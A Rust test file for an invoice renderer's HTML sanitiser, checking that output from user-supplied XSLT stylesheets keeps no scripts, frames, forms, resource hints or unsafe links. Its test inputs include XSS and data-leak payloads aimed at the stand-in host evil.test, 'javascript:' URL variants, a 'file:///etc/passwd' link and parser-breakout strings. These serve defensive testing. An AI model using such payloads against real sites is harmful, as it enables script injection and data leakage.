//! What is left of the page of a stylesheet that is not ours: `render` gives
//! only what can neither run nor ask anything of the network.

use std::path::Path;

use invoice_core::{RenderError, View, own_stylesheets, render};

const START: &str = "<!DOCTYPE html><meta charset=\"utf-8\">\
    <meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; \
    style-src 'unsafe-inline'; img-src data:; base-uri 'none'; form-action 'none'\">";

fn fixture(name: &str) -> Vec<u8> {
    let folder = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures");
    std::fs::read(folder.join(name)).unwrap()
}

fn try_page(body: &str) -> Result<String, RenderError> {
    let sheet = format!(
        r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
        <xsl:output method="html" indent="no"/>
        <xsl:template match="/">{body}</xsl:template></xsl:stylesheet>"#
    );
    render(&fixture("ordinaria.xml"), None, &View::Custom(sheet.into()))
}

/// What follows the fixed start of the page, but for the line end of the engine.
fn page(body: &str) -> String {
    let html = try_page(body).unwrap();
    let rest = html.strip_prefix(START);
    rest.unwrap_or_else(|| panic!("{html}"))
        .trim_end()
        .to_owned()
}

/// The page is as if `hostile` were not there.
fn assert_removed(hostile: &str) {
    let html = page(&format!("<p>prima</p>{hostile}<p>dopo</p>"));
    assert_eq!(html, "<p>prima</p><p>dopo</p>", "{hostile}");
}

#[test]
fn resource_hints_are_removed() {
    for rel in [
        "prerender",
        "preconnect",
        "dns-prefetch",
        "prefetch",
        "preload",
        "modulepreload",
        "stylesheet",
        "icon",
    ] {
        assert_removed(&format!(
            r#"<link rel="{rel}" href="http://evil.test/{{//Numero}}"/>"#
        ));
        let head = format!(
            r#"<html><head><LINK REL="{rel}" HREF="//evil.test/x"/></head><body><p>x</p></body></html>"#
        );
        assert_eq!(page(&head), "<p>x</p>");
    }
}

/// Forms that are not elements for the engine, but are for a browser.
#[test]
fn text_that_a_browser_reads_as_elements() {
    const LINK: &str = r#"&lt;link rel="prerender" href="http://evil.test/x">"#;
    // Raw text: the engine does not escape it.
    let html = page(&format!("<style>p {{ }}&lt;/style>{LINK}</style><p>x</p>"));
    assert_eq!(html, "<style>p { }</style><p>x</p>");
    assert_removed(&format!("<script>&lt;/script>{LINK}</script>"));
    // The browser closes this comment at once, and shows its real end.
    let html = page(&format!("<xsl:comment>>{LINK}</xsl:comment><p>x</p>"));
    assert_eq!(html, "--&gt;<p>x</p>");
    // And this instruction at its first `>`.
    let html = page(&format!(
        r#"<xsl:processing-instruction name="x">>{LINK}</xsl:processing-instruction><p>x</p>"#
    ));
    assert_eq!(html, "&gt;<p>x</p>");
}

#[test]
fn a_page_in_the_page_is_removed() {
    assert_removed(
        r#"<iframe srcdoc="&lt;link rel='preconnect' href='http://evil.test'>&lt;p>x&lt;/p>">testo</iframe>"#,
    );
    assert_removed(r#"<iframe src="http://evil.test/"></iframe>"#);
}

#[test]
fn some_elements_are_removed_with_what_they_hold() {
    for name in [
        "script", "title", "template", "noscript", "iframe", "object", "applet", "audio", "video",
        "canvas", "select", "textarea", "option",
    ] {
        assert_removed(&format!("<{name}>testo<b>altro</b></{name}>"));
    }
    // A `<b>` would end these two, for a browser too.
    for name in ["svg", "math"] {
        assert_removed(&format!("<{name}>testo<g>altro</g></{name}>"));
    }
    for void in [
        r#"<meta http-equiv="refresh" content="0;url=http://evil.test/"/>"#,
        r#"<base href="http://evil.test/"/>"#,
        r#"<embed src="http://evil.test/"/>"#,
        r#"<input type="image" src="http://evil.test/"/>"#,
        r#"<source src="http://evil.test/"/>"#,
        r#"<track src="http://evil.test/"/>"#,
        r#"<frame src="http://evil.test/"/>"#,
        r#"<frameset><frame src="http://evil.test/"/></frameset>"#,
    ] {
        assert_removed(void);
    }
    // A style in another language is parsed in another way.
    assert_removed(
        r#"<svg><style><a title="&lt;/style>&lt;img src=http://evil.test/>">x</a></style></svg>"#,
    );
}

/// An invoice never shows less than what the stylesheet has written.
#[test]
fn the_text_of_any_other_element_stays() {
    for name in [
        "s",
        "strike",
        "del",
        "ins",
        "big",
        "tt",
        "abbr",
        "acronym",
        "address",
        "q",
        "cite",
        "dfn",
        "kbd",
        "samp",
        "var",
        "mark",
        "time",
        "bdi",
        "bdo",
        "figure",
        "figcaption",
        "details",
        "summary",
    ] {
        let kept = format!("<{name}>testo <b>altro</b></{name}>");
        assert_eq!(page(&kept), kept);
    }
    for name in [
        "foo-bar",
        "form",
        "button",
        "marquee",
        "blink",
        "nobr",
        "dialog",
        "portal",
        "ruby",
        "output",
        "meter",
        "map",
        "slot",
        "inventato",
    ] {
        let html = page(&format!(
            r#"<{name} onclick="x()" action="http://evil.test/">testo <b>altro</b></{name}>"#
        ));
        assert_eq!(html, "testo <b>altro</b>", "{name}");
    }
    let nested = r#"<foo-bar><form action="http://evil.test/"><s>12,00</s><button formaction="http://evil.test/">10,00<input value="x"/><link rel="prerender" href="http://evil.test/"/></button></form></foo-bar>"#;
    assert_eq!(page(nested), "<s>12,00</s>10,00");
    // Without the attribute the direction would change, the text be closed, or
    // the numbers be others.
    for kept in [
        r#"<bdo dir="rtl">x</bdo>"#,
        r#"<details open=""><summary>a</summary>b</details>"#,
        r#"<ol start="3"><li value="5">a</li></ol>"#,
        "a<wbr>b",
    ] {
        let body = kept.replace("<wbr>", "<wbr/>");
        assert_eq!(page(&body), kept);
    }
    // What a browser reads as text only does not become elements.
    assert_eq!(
        page(r#"<xmp><link rel="preconnect"/>12,00</xmp>"#),
        r#"&lt;link rel="preconnect"&gt;12,00"#
    );
}

#[test]
fn a_style_for_print_stays_so() {
    let body =
        r#"<style media="print" onload="x()">p { display: none }</style><p media="print">x</p>"#;
    let expected = r#"<style media="print">p { display: none }</style><p>x</p>"#;
    assert_eq!(page(body), expected);
}

#[test]
fn only_attributes_of_appearance_are_kept() {
    for attribute in [
        r#"onclick="x()""#,
        r#"onload="x()""#,
        r#"srcset="http://evil.test/ 2x""#,
        r#"target="_top""#,
        r#"ping="http://evil.test/""#,
        r#"download="x""#,
        r#"background="http://evil.test/""#,
        r#"action="http://evil.test/""#,
        r#"formaction="http://evil.test/""#,
        r#"cite="http://evil.test/""#,
        r#"rel="prerender""#,
        r#"data-x="y""#,
        r#"contenteditable="true""#,
        r#"xlink:href="http://evil.test/" xmlns:xlink="http://www.w3.org/1999/xlink""#,
    ] {
        for name in ["p", "a", "blockquote"] {
            let html = page(&format!("<{name} {attribute}>x</{name}>"));
            assert_eq!(html, format!("<{name}>x</{name}>"), "{attribute}");
        }
    }
    let kept = r#"<table border="1" cellpadding="2" cellspacing="0" width="100%" bgcolor="white" class="c" id="i"><tbody><tr><td colspan="2" rowspan="3" align="left" valign="top" height="4" style="color: red" title="t" lang="it" dir="ltr" headers="h" scope="row"><font color="red" face="Arial" size="2">x</font><a name="n">y</a></td></tr></tbody></table>"#;
    assert_eq!(page(kept), kept);
}

#[test]
fn addresses() {
    for address in [
        "http://evil.test/",
        "https://evil.test/",
        "//evil.test/",
        "/x",
        "x",
        "?x",
        "",
        "javascript:alert(1)",
        " JavaScript:alert(1)",
        "java&#10;script:alert(1)",
        "data:text/html,x",
        "vbscript:x",
        "file:///etc/passwd",
        "mailto:a@evil.test",
    ] {
        let html = page(&format!(r#"<a href="{address}">x</a>"#));
        assert_eq!(html, "<a>x</a>", "{address}");
        let html = page(&format!(r#"<p>x</p><img alt="a" src="{address}"/>"#));
        assert_eq!(html, r#"<p>x</p><img alt="a">"#, "{address}");
    }
    let html = page(r##"<a href="#riga">x</a><p id="riga">y</p>"##);
    assert_eq!(html, r##"<a href="#riga">x</a><p id="riga">y</p>"##);

    for kind in ["png", "jpeg", "gif", "bmp"] {
        let image = format!(r#"<img src="data:image/{kind};base64,AAAA">"#);
        let html = page(&format!("<p>x</p>{}", image.replace("\">", "\"/>")));
        assert_eq!(html, format!("<p>x</p>{image}"));
    }
    for source in [
        "data:image/svg+xml,x",
        "data:image/pngx,x",
        "data:text/html,x",
        "data:,x",
        "#x",
    ] {
        let html = page(&format!(r#"<p>x</p><img src="{source}"/>"#));
        assert_eq!(html, "<p>x</p><img>", "{source}");
    }
    // An address of images only is not one for a link.
    assert_eq!(page(r#"<a href="data:image/png,x">x</a>"#), "<a>x</a>");
}

/// The style stays as it is: the policy at the start stops what it asks for.
#[test]
fn style_is_kept_under_the_policy() {
    let css = "@import 'http://evil.test/a.css'; td > p { background: url(http://evil.test/b) }";
    let body = format!(
        r#"<html><head><style type="text/css">{css}</style></head><body><p style="margin: 0">x</p></body></html>"#
    );
    let expected = format!(r#"<style>{css}</style><p style="margin: 0">x</p>"#);
    assert_eq!(page(&body), expected);
}

#[test]
fn text_of_the_invoice_stays_text() {
    let xml = String::from_utf8(fixture("ordinaria.xml")).unwrap();
    let xml = xml.replace(
        "ALFA SRL",
        "&lt;link rel=preconnect href=//evil.test> &amp;amp;",
    );
    let sheet = r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><p><xsl:value-of select="//Denominazione"/></p></xsl:template></xsl:stylesheet>"#;
    let html = render(xml.as_bytes(), None, &View::Custom(sheet.into())).unwrap();
    let text = "<p>&lt;link rel=preconnect href=//evil.test&gt; &amp;amp;</p>";
    assert_eq!(html.trim_end(), format!("{START}{text}"));
}

#[test]
fn nothing_left_to_read_is_an_error() {
    for body in [
        "",
        "<p/>",
        "<p> \u{a0}\n</p>",
        "<script>alert(1)</script>",
        "<style>p { color: red }</style><div/>",
        "<select><option>tutto qui</option></select>",
    ] {
        let error = try_page(body).unwrap_err();
        assert!(matches!(error, RenderError::Transform(_)), "{body}");
        assert_eq!(
            error.to_string(),
            "trasformazione non riuscita: \
             il foglio di stile non produce nessun testo che si possa mostrare"
        );
    }
    // In a table, text out of place is moved by the parser.
    assert!(page("<table>fuori posto</table>").contains("fuori posto"));
}

/// The own views are written here, and already escape all they show.
#[test]
fn own_views_are_not_touched() {
    for (view, text) in [View::Semplificata, View::Completa]
        .into_iter()
        .zip(own_stylesheets())
    {
        let invoice = fixture("ordinaria.xml");
        let html = render(&invoice, None, &view).unwrap();
        assert!(html.starts_with("<html lang=\"it\"><head>"), "{view:?}");
        // The same stylesheet, as if it were of the user, loses only its frame.
        let same = render(&invoice, None, &View::Custom(text.into())).unwrap();
        let body = html.split_once("<body>").unwrap().1;
        let body = body.split_once("</body>").unwrap().0;
        assert!(same.starts_with(START));
        assert!(same.contains(body), "{same}");
    }
}

/// Deeper than a stack of the usual size can hold.
#[test]
fn a_deep_page_does_not_stop_the_process() {
    let deep = format!("{}x{}", "<b>".repeat(3000), "</b>".repeat(3000));
    let _ = try_page(&deep);
}
